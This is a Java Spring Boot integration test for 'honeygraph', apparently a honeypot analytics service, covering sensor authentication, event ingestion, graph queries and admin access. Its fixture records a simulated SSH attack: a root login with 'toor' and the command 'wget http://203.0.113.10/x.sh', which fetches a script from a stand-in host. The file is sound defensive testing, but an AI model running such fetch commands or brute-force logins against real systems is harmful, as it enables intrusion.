package com.tkrcet.honeygraph;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.security.test.context.support.WithMockUser;
import org.springframework.test.web.servlet.MockMvc;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest(properties = {
        "honeygraph.storage.mode=MEMORY",
        "honeygraph.sensor.api-key=test-sensor-key",
        "honeygraph.users.admin-password=test-admin",
        "honeygraph.users.analyst-password=test-analyst",
        "honeygraph.simulator.enabled=true",
        "honeygraph.simulator.auto-start=false",
        "honeygraph.simulator.backfill-sessions=150"})
@AutoConfigureMockMvc
class ApiIntegrationTest {

    @Autowired
    MockMvc mvc;

    private static final String EVENT = """
            {"sensorId":"hp-hyd-ssh","srcIp":"198.51.100.77","dstPort":22,"protocol":"ssh","countryCode":"NL",
             "logins":[{"username":"root","password":"toor","success":true}],
             "commands":["wget http://203.0.113.10/x.sh"],
             "downloads":[{"url":"http://203.0.113.10/x.sh","sha256":"feedbeef"}]}""";

    @Test
    void sensorsMustAuthenticate() throws Exception {
        mvc.perform(post("/api/v1/ingest/events").contentType(MediaType.APPLICATION_JSON).content(EVENT))
                .andExpect(status().isUnauthorized());
        mvc.perform(post("/api/v1/ingest/events").header("X-Sensor-Key", "wrong")
                        .contentType(MediaType.APPLICATION_JSON).content(EVENT))
                .andExpect(status().isUnauthorized());
    }

    @Test
    void ingestedSessionBecomesQueryableGraph() throws Exception {
        mvc.perform(post("/api/v1/ingest/events").header("X-Sensor-Key", "test-sensor-key")
                        .contentType(MediaType.APPLICATION_JSON).content(EVENT))
                .andExpect(status().isCreated())
                .andExpect(jsonPath("$.severity").value("CRITICAL"));
        mvc.perform(get("/api/v1/actors/198.51.100.77").with(
                        org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.user("analyst").roles("ANALYST")))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.malware").value(1));
    }

    @Test
    @WithMockUser(roles = "ANALYST")
    void analyticsEndpointsRespond() throws Exception {
        mvc.perform(get("/api/v1/stats/overview")).andExpect(status().isOk()).andExpect(jsonPath("$.nodes").isNumber());
        mvc.perform(get("/api/v1/analytics/communities")).andExpect(status().isOk()).andExpect(jsonPath("$.modularity").isNumber());
        mvc.perform(get("/api/v1/graph").param("limit", "20")).andExpect(status().isOk()).andExpect(jsonPath("$.nodes").isArray());
        mvc.perform(get("/api/v1/iocs/stix")).andExpect(status().isOk()).andExpect(jsonPath("$.type").value("bundle"));
    }

    @Test
    @WithMockUser(roles = "ANALYST")
    void onlyAdminsCanReset() throws Exception {
        mvc.perform(post("/api/v1/admin/reset").with(
                        org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.csrf()))
                .andExpect(status().isForbidden());
    }

    @Test
    void landingIsPublicAndConsoleIsProtected() throws Exception {
        mvc.perform(get("/")).andExpect(status().isOk());
        mvc.perform(get("/app/dashboard")).andExpect(status().is3xxRedirection());
    }
}
